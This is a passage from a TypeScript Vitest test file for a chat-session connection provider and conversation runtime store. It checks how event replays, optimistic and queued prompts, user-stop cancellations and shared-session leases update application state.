          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical,
      })

      expect(canonical).not.toHaveBeenCalled()
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage
      ).toBeNull()
      expect(h.store!.getConnection(TAB)).toMatchObject({
        acceptedCompletionMessageId: null,
        acceptedCompletionRuntimeConversationIds: null,
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it.each([
    {
      label: "ordinary",
      stopReason: "end_turn" as const,
      terminationSource: undefined,
    },
    {
      label: "user-stop",
      stopReason: "cancelled" as const,
      terminationSource: "user_stop" as const,
    },
  ])(
    "does not retain an accepted marker for an exact-owner untrusted $label replay",
    async ({ stopReason, terminationSource }) => {
      const {
        noteUserStopTurnOwnership,
        useConversationRuntimeStore,
        resetConversationRuntimeStore,
      } = await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess")
      runtimeActions.appendOptimisticTurn(
        42,
        {
          id: "message-a",
          role: "user",
          blocks: [{ type: "text", text: "current prompt A" }],
          timestamp: "2026-08-25T07:31:50.000Z",
        },
        "message-a"
      )
      if (terminationSource === "user_stop") {
        noteUserStopTurnOwnership(42)
      }

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
        })

        const handlers = latestAttachHandlers()
        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "conn",
                seq: 1,
                type: "user_message",
                message_id: "message-a",
                blocks: [{ type: "text", text: "current prompt A" }],
              },
              {
                connection_id: "conn",
                seq: 2,
                type: "status_changed",
                status: "prompting",
              },
              content("conn", 3, "current reply A"),
              {
                connection_id: "conn",
                seq: 4,
                type: "turn_complete",
                session_id: "sess",
                stop_reason: stopReason,
                mark_awaiting_reply: false,
                ...(terminationSource
                  ? {
                      termination_source: terminationSource,
                      provider_turn_id: null,
                    }
                  : {}),
              },
            ],
            4
          )
        })

        expect(
          useConversationRuntimeStore
            .getState()
            .byConversationId.get(42)
            ?.localTurns.map((turn) => turn.role)
        ).toEqual(["user", "assistant"])
        expect(h.store!.getConnection(TAB)).toMatchObject({
          acceptedCompletionMessageId: null,
          acceptedCompletionRuntimeConversationIds: null,
        })

        runtimeActions.removeConversation(42)
        runtimeActions.setExternalId(42, "sess")
        const canonical = vi.fn((message: LiveMessage, isLive: boolean) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return true
        })
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical,
        })

        expect(canonical).not.toHaveBeenCalled()
        expect(
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.localTurns
        ).toEqual([])
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it("does not let an untrusted replay consume a different optimistic prompt", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "codex-session")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-b",
        role: "user",
        blocks: [{ type: "text", text: "current prompt B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "message-b"
    )

    try {
      h.isDesktop = false
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "codex", "/work", "codex-session", 42)
      })

      const handlers = latestAttachHandlers()
      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "spawned-conn",
              seq: 1,
              type: "user_message",
              message_id: "message-a",
              blocks: [{ type: "text", text: "old prompt A" }],
            },
            {
              connection_id: "spawned-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("spawned-conn", 3, "old reply A"),
            {
              connection_id: "spawned-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "codex-session",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ],
          4
        )
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "message-b",
      ])
      expect(runtime?.localTurns).toEqual([])
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.syncState).toBe("awaiting_persist")
      expect(h.store!.getConnection(TAB)).toMatchObject({
        acceptedCompletionMessageId: null,
        acceptedCompletionRuntimeConversationIds: null,
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("parks a newer optimistic prompt before an authoritative terminal-only frame", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:00.000Z",
      },
      "message-a"
    )

    try {
      h.eventStreamValue = null
      h.acpConnect.mockResolvedValue("owner-conn")
      await mountProvider()
      await act(async () => {
        await Promise.resolve()
        await Promise.resolve()
        await h.actions!.connect(TAB, "claude_code", "/work", "sess-1", 42)
      })
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "user_message",
              message_id: "message-a",
              blocks: [{ type: "text", text: "turn A" }],
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 3, "reply A"),
          ])
        )
        h.runAnimationFrame()
      })

      runtimeActions.appendOptimisticTurn(
        42,
        {
          id: "message-b",
          role: "user",
          blocks: [{ type: "text", text: "future turn B" }],
          timestamp: "2026-08-25T07:31:50.000Z",
        },
        "message-b"
      )

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(
        runtime?.localTurns
          .filter((turn) => turn.role === "user")
          .map((turn) => turn.id)
      ).toEqual(["message-a"])
      expect(
        runtime?.localTurns
          .filter((turn) => turn.role === "assistant")
          .map((turn) => turn.blocks)
      ).toEqual([[{ type: "text", text: "reply A" }]])
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "message-b",
      ])
      expect(runtime?.queuedOptimisticTurnIds).toEqual(["message-b"])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("completes an authoritative terminal-only frame across a full sink gap", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:00.000Z",
      },
      "message-a"
    )

    try {
      h.eventStreamValue = null
      h.acpConnect.mockResolvedValue("owner-conn")
      await mountProvider()
      await act(async () => {
        await Promise.resolve()
        await Promise.resolve()
        await h.actions!.connect(TAB, "claude_code", "/work", "sess-1", 42)
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "user_message",
              message_id: "message-a",
              blocks: [{ type: "text", text: "turn A" }],
            },
            content("owner-conn", 3, "reply A"),
          ])
        )
        h.runAnimationFrame()
      })

      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage
      ).toBeNull()
      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        pendingUserMessage: { messageId: "message-a" },
      })

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns).toEqual([])
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.localTurns.map((turn) => turn.role)).toEqual([
        "user",
        "assistant",
      ])
      expect(runtime?.localTurns.slice(-1)[0]?.blocks).toEqual([
        { type: "text", text: "reply A" },
      ])
      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "connected",
        lastAppliedSeq: 4,
        acceptedCompletionRuntimeConversationIds: [42],
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("does not let an untrusted user-stop replay borrow another turn's cancel fence", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "codex-session")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-b",
        role: "user",
        blocks: [{ type: "text", text: "current prompt B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "message-b"
    )
    noteUserStopTurnOwnership(42)

    try {
      h.isDesktop = false
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "codex", "/work", "codex-session", 42)
      })

      const handlers = latestAttachHandlers()
      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "spawned-conn",
              seq: 1,
              type: "user_message",
              message_id: "message-a",
              blocks: [{ type: "text", text: "old prompt A" }],
            },
            {
              connection_id: "spawned-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("spawned-conn", 3, "old cancelled reply A"),
            {
              connection_id: "spawned-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "codex-session",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
            },
          ],
          4
        )
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "message-b",
      ])
      expect(runtime?.queuedOptimisticTurnIds).toEqual([])
      expect(runtime?.localTurns).toEqual([])
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.syncState).toBe("awaiting_persist")
      expect(h.store!.getConnection(TAB)).toMatchObject({
        acceptedCompletionMessageId: null,
        acceptedCompletionRuntimeConversationIds: null,
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("rejects an untrusted user-stop replay without an exact prompt id", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "codex-session")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-b",
        role: "user",
        blocks: [{ type: "text", text: "current prompt B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "message-b"
    )
    noteUserStopTurnOwnership(42)

    try {
      h.isDesktop = false
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "codex", "/work", "codex-session", 42)
      })

      const handlers = latestAttachHandlers()
      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "spawned-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("spawned-conn", 2, "old cancelled reply A"),
            {
              connection_id: "spawned-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "codex-session",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
            },
          ],
          3
        )
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "message-b",
      ])
      expect(runtime?.queuedOptimisticTurnIds).toEqual([])
      expect(runtime?.localTurns).toEqual([])
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.syncState).toBe("awaiting_persist")
      expect(h.store!.getConnection(TAB)).toMatchObject({
        acceptedCompletionMessageId: null,
        acceptedCompletionRuntimeConversationIds: null,
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it.each(
    [false, true].flatMap((registerSink) =>
      (["empty", "tool-only", "same-text", "prefix-text"] as const).map(
        (replyKind) => ({
          label: `${replyKind} ${registerSink ? "with" : "without"} a sink`,
          registerSink,
          replyKind,
        })
      )
    )
  )(
    "keeps a fresh repeated-prompt resume replay $label",
    async ({ registerSink, replyKind }) => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess")
      const settledTurns = [
        {
          id: "parser-user-old",
          role: "user" as const,
          blocks: [{ type: "text" as const, text: "repeat prompt" }],
          timestamp: "2026-08-25T07:30:00.000Z",
        },
        {
          id: "parser-assistant-old",
          role: "assistant" as const,
          blocks: [
            {
              type: "text" as const,
              text: "already persisted full reply",
            },
          ],
          timestamp: "2026-08-25T07:30:01.000Z",
        },
      ]
      useConversationRuntimeStore.setState((state) => {
        const current = state.byConversationId.get(42)!
        const byConversationId = new Map(state.byConversationId)
        byConversationId.set(42, {
          ...current,
          detail: {
            summary: {
              id: 42,
              folder_id: 1,
              title: null,
              title_locked: false,
              auto_title_finalized: false,
              agent_type: "claude_code",
              status: "active",
              awaiting_reply_token: null,
              kind: "regular",
              model: null,
              git_branch: null,
              external_id: "sess",
              message_count: 2,
              child_count: 0,
              created_at: "2026-08-25T07:30:00.000Z",
              updated_at: "2026-08-25T07:30:01.000Z",
              pinned_at: null,
            },
            turns: settledTurns,
          },
        })
        return { byConversationId }
      })

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
        })
        const handlers = latestAttachHandlers()
        h.denormalizeSnapshot.mockReturnValue(
          estimatorSnapshotPatch({
            connectionId: "conn",
            conversationId: 42,
            status: "connected",
            sessionId: "sess",
            liveMessage: null,
            eventSeq: 10,
          })
        )
        hydrateSnapshot(handlers, { event_seq: 10 } as LiveSessionSnapshot)

        if (registerSink) {
          h.actions!.registerLiveSinks(TAB, {
            runtimeConversationId: 42,
            canonical: (message, isLive) => {
              runtimeActions.setLiveMessage(42, message, isLive)
              return (
                useConversationRuntimeStore.getState().byConversationId.get(42)
                  ?.liveMessage === message
              )
            },
          })
        }

        const outputEvents: EventEnvelope[] =
          replyKind === "empty"
            ? []
            : replyKind === "tool-only"
              ? [
                  {
                    connection_id: "conn",
                    seq: 14,
                    type: "tool_call",
                    tool_call_id: "fresh-tool",
                    title: "Read",
                    kind: "read",
                    status: "completed",
                    content: null,
                    raw_input: '{"path":"fresh.txt"}',
                    raw_output: "fresh output",
                  },
                ]
              : [
                  content(
                    "conn",
                    14,
                    replyKind === "same-text"
                      ? "already persisted full reply"
                      : "already persisted"
                  ),
                ]
        const terminalSeq = 14 + outputEvents.length
        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "conn",
                seq: 11,
                type: "prompt_dispatch_started",
                generation: 1,
                turn: {
                  turn_id: "turn-new",
                  queue_item_id: "queue-new",
                  enqueue_seq: 2,
                  client_message_id: "message-new",
                  stop_requested: false,
                },
              },
              {
                connection_id: "conn",
                seq: 12,
                type: "user_message",
                message_id: "message-new",
                blocks: [{ type: "text", text: "repeat prompt" }],
              },
              {
                connection_id: "conn",
                seq: 13,
                type: "status_changed",
                status: "prompting",
              },
              ...outputEvents,
              {
                connection_id: "conn",
                seq: terminalSeq,
                type: "turn_complete",
                session_id: "sess",
                stop_reason: "end_turn",
                mark_awaiting_reply: false,
              },
            ],
            terminalSeq,
            10
          )
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.detail?.turns).toBe(settledTurns)
        expect(
          runtime?.localTurns
            .filter((turn) => turn.role === "user")
            .map((turn) => turn.id)
        ).toEqual(["message-new"])
        const localAssistants =
          runtime?.localTurns.filter((turn) => turn.role === "assistant") ?? []
        if (replyKind === "empty") {
          expect(localAssistants).toEqual([])
        } else if (replyKind === "tool-only") {
          expect(localAssistants).toHaveLength(1)
          expect(localAssistants[0]?.blocks).toEqual(
            expect.arrayContaining([
              expect.objectContaining({
                type: "tool_use",
                tool_use_id: "fresh-tool",
              }),
            ])
          )
        } else {
          expect(
            localAssistants.flatMap((turn) =>
              turn.blocks.flatMap((block) =>
                block.type === "text" ? [block.text] : []
              )
            )
          ).toEqual([
            replyKind === "same-text"
              ? "already persisted full reply"
              : "already persisted",
          ])
        }
        expect(runtime?.optimisticTurns).toEqual([])
        expect(runtime?.liveMessage).toBeNull()
        expect(h.store!.getConnection(TAB)).toMatchObject({
          acceptedCompletionMessageId: expect.any(String),
          acceptedCompletionRuntimeConversationIds: [42],
        })
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it("keeps an already-promoted mapped round settled without a sink", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess")
    runtimeActions.appendViewerUserTurn(42, {
      id: "message-a",
      role: "user",
      blocks: [{ type: "text", text: "turn A" }],
      timestamp: "2026-08-25T07:30:00.000Z",
    })
    const settledReply: LiveMessage = {
      id: "settled-reply",
      role: "assistant",
      content: [{ type: "text", text: "reply A" }],
      startedAt: Date.parse("2026-08-25T07:30:01.000Z"),
    }
    runtimeActions.setLiveMessage(42, settledReply, true)
    runtimeActions.completeTurn(42, settledReply)
    const originalTurns = useConversationRuntimeStore
      .getState()
      .byConversationId.get(42)?.localTurns

    try {
      h.isDesktop = false
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })
      const handlers = latestAttachHandlers()
      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "conn",
              seq: 1,
              type: "prompt_dispatch_started",
              generation: 1,
              turn: {
                turn_id: "turn-a",
                queue_item_id: "queue-a",
                enqueue_seq: 1,
                client_message_id: "message-a",
                stop_requested: false,
              },
            },
            {
              connection_id: "conn",
              seq: 2,
              type: "user_message",
              message_id: "message-a",
              blocks: [{ type: "text", text: "turn A" }],
            },
            {
              connection_id: "conn",
              seq: 3,
              type: "status_changed",
              status: "prompting",
            },
            content("conn", 4, "reply A"),
            {
              connection_id: "conn",
              seq: 5,
              type: "turn_complete",
              session_id: "sess",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ],
          5
        )
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.localTurns).toBe(originalTurns)
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.optimisticTurns).toEqual([])
      expect(h.store!.getConnection(TAB)).toMatchObject({
        acceptedCompletionMessageId: null,
        acceptedCompletionRuntimeConversationIds: null,
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("promotes a queued optimistic turn after shared dispatch starts", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-b",
        role: "user",
        blocks: [{ type: "text", text: "queued turn B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "message-b",
      { queuePending: true }
    )

    try {
      h.isDesktop = false
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 1,
        type: "prompt_dispatch_started",
        generation: 1,
        turn: {
          turn_id: "turn-b",
          queue_item_id: "queue-b",
          enqueue_seq: 2,
          client_message_id: "message-b",
          stop_requested: false,
        },
      })
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 2,
        type: "user_message",
        message_id: "message-b",
        blocks: [{ type: "text", text: "queued turn B" }],
      })
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 3,
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, content("conn", 4, "reply B"))
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 5,
        type: "turn_complete",
        session_id: "sess",
        stop_reason: "end_turn",
        mark_awaiting_reply: false,
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns).toEqual([])
      expect(runtime?.queuedOptimisticTurnIds).toEqual([])
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "queued turn B" }] },
        { role: "assistant", blocks: [{ type: "text", text: "reply B" }] },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it.each([
    ["sess-a", "sess-b", "sess-a"],
    [null, null, undefined],
  ] as const)(
    "does not activate a same-id queued turn from another shared session",
    async (ownerSessionId, otherSessionId, connectionSessionId) => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      for (const [conversationId, sessionId] of [
        [42, ownerSessionId],
        [43, otherSessionId],
      ] as const) {
        if (sessionId != null) {
          runtimeActions.setExternalId(conversationId, sessionId)
        }
        runtimeActions.appendOptimisticTurn(
          conversationId,
          {
            id: "shared-message-id",
            role: "user",
            blocks: [{ type: "text", text: `queued in ${conversationId}` }],
            timestamp: "2026-08-25T07:31:50.000Z",
          },
          "shared-message-id",
          { queuePending: true }
        )
      }

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(
            TAB,
            "claude_code",
            "/work",
            connectionSessionId,
            42
          )
        })

        emitAcpEvent(latestAttachHandlers(), {
          connection_id: "conn",
          seq: 1,
          type: "prompt_dispatch_started",
          generation: 1,
          turn: {
            turn_id: "turn-a",
            queue_item_id: "queue-a",
            enqueue_seq: 1,
            client_message_id: "shared-message-id",
            stop_requested: false,
          },
        })

        const owner = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        const other = useConversationRuntimeStore
          .getState()
          .byConversationId.get(43)
        expect(owner?.queuedOptimisticTurnIds).toEqual([])
        expect(owner?.activeTurnToken).toBe("shared-message-id")
        expect(other?.optimisticTurns.map((turn) => turn.id)).toEqual([
          "shared-message-id",
        ])
        expect(other?.queuedOptimisticTurnIds).toEqual(["shared-message-id"])
        expect(other?.activeTurnToken).toBeNull()
        expect(other?.syncState).toBe("idle")
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it("notifies useConnection for queue and queue-failure projections", async () => {
    h.isDesktop = false
    await mountProvider(<ConnectionProjectionProbe contextKey={TAB} />)
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "conn",
      type: "prompt_queued",
      generation: 1,
      item: {
        queue_item_id: "queue-1",
        enqueue_seq: 1,
        client_message_id: "message-1",
        visible_text: "keep visible",
        visible_text_truncated: false,
        attachment_count: 0,
        submitted_at: "2026-01-01T00:00:00.000Z",
        state: "queued",
      },
    })
    await waitFor(() => {
      expect(screen.getByTestId("connection-projection")).toHaveTextContent(
        "queue-1:queued:none"
      )
    })

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "conn",
      type: "prompt_queue_item_failed",
      generation: 1,
      queue_item_id: "queue-1",
      error_code: "prompt_hydration_failed",
    })
    await waitFor(() => {
      expect(screen.getByTestId("connection-projection")).toHaveTextContent(
        "queue-1:failed:prompt_hydration_failed"
      )
    })
  })

  it("notifies useConnection for a session-failure projection", async () => {
    h.isDesktop = false
    await mountProvider(<ConnectionProjectionProbe contextKey={TAB} />)
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "conn",
      type: "session_failure",
      record: {
        id: "failure-1",
        revision: 1,
        category: "connection",
        severity: "error",
        title: "Connection dropped",
        actions: ["new_session"],
      },
    })

    await waitFor(() => {
      expect(screen.getByTestId("connection-projection")).toHaveTextContent(
        "failure-1:Connection dropped"
      )
    })
  })

  it("notifies useConnection for an async-task-only frame", async () => {
    h.isDesktop = false
    await mountProvider(<ConnectionProjectionProbe contextKey={TAB} />)
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "conn",
      type: "async_task",
      delta: {
        task_id: "task-1",
        spawned: true,
        name: "pnpm test",
      },
    })

    await waitFor(() => {
      expect(screen.getByTestId("connection-projection")).toHaveTextContent(
        "task-1:pnpm test"
      )
    })
  })

  it("locally dismisses a failed shared prompt without backend cancellation", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "conn",
      type: "prompt_queued",
      generation: 1,
      item: {
        queue_item_id: "queue-failed",
        enqueue_seq: 1,
        client_message_id: "message-failed",
        visible_text: "recover me",
        visible_text_truncated: false,
        attachment_count: 0,
        submitted_at: "2026-01-01T00:00:00.000Z",
        state: "queued",
      },
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "conn",
      type: "prompt_queue_item_failed",
      generation: 1,
      queue_item_id: "queue-failed",
      error_code: "prompt_hydration_failed",
    })
    expect(h.store!.getConnection(TAB)?.sharedSession?.queue).toEqual([
      expect.objectContaining({
        queueItemId: "queue-failed",
        state: "failed",
      }),
    ])

    act(() => {
      h.actions!.dismissFailedSharedPrompt(TAB, "queue-failed")
    })

    expect(h.store!.getConnection(TAB)?.sharedSession?.queue).toEqual([])
    expect(h.acpCancelQueuedPrompt).not.toHaveBeenCalled()
  })

  it.each(["created", "attached"] as const)(
    "%s shared dispositions install the same client-owned state and attach immediately",
    async (disposition) => {
      h.isDesktop = false
      h.acpConnectOrAttach.mockResolvedValue(
        sharedResponse({ disposition, phase: "bootstrapping" })
      )
      await mountProvider()

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })

      expect(h.store!.getConnection(TAB)?.sharedSession).toMatchObject({
        generation: 1,
        leaseId: "lease-1",
        phase: { phase: "bootstrapping" },
      })
      expect(h.attach).toHaveBeenCalledWith(
        "conn",
        {
          reconnectMode: "cold",
          shared: { generation: 1, leaseId: "lease-1" },
        },
        expect.anything()
      )
    }
  )

  it("keeps independent views of one shared session on distinct lease identities", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach
      .mockResolvedValueOnce(sharedResponse())
      .mockResolvedValueOnce(sharedResponse({ leaseId: "lease-2" }))
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      await h.actions!.connect(
        "second-view",
        "claude_code",
        "/work",
        "sess",
        42
      )
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "first" }])
      await h.actions!.sendPrompt("second-view", [
        { type: "text", text: "second" },
      ])
    })

    const first = h.acpConnectOrAttach.mock.calls[0]![0]
    const second = h.acpConnectOrAttach.mock.calls[1]![0]
    expect(first.clientInstanceId).not.toBe(second.clientInstanceId)
    expect(first.deviceId).toBe(second.deviceId)
    expect(acpPromptMock.mock.calls[0]?.[6]).toMatchObject({
      leaseId: "lease-1",
      clientInstanceId: first.clientInstanceId,
    })
    expect(acpPromptMock.mock.calls[1]?.[6]).toMatchObject({
      leaseId: "lease-2",
      clientInstanceId: second.clientInstanceId,
    })
    await act(async () => {
      await h.actions!.disconnect(TAB, "idle_timeout")
      await h.actions!.sendPrompt("second-view", [
        { type: "text", text: "still here" },
      ])
    })
    expect(h.acpReleaseLease).toHaveBeenCalledTimes(1)
    expect(h.acpReleaseLease).toHaveBeenCalledWith("conn", 1, "lease-1")
    expect(h.acpTerminateSharedSession).not.toHaveBeenCalled()
    expect(acpPromptMock.mock.calls.at(-1)?.[6]).toMatchObject({
      leaseId: "lease-2",
      clientInstanceId: second.clientInstanceId,
    })
  })

  it("retains a known shared lease when a child view restores its failed attach", async () => {
    h.isDesktop = false
    await mountProvider()
    await act(async () => {
      await h.actions!.connect("conn", "claude_code", "/work", "sess", 42)
    })
    act(() =>
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    )
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "conn",
        parentConnectionId: "parent",
        parentToolUseId: "tool",
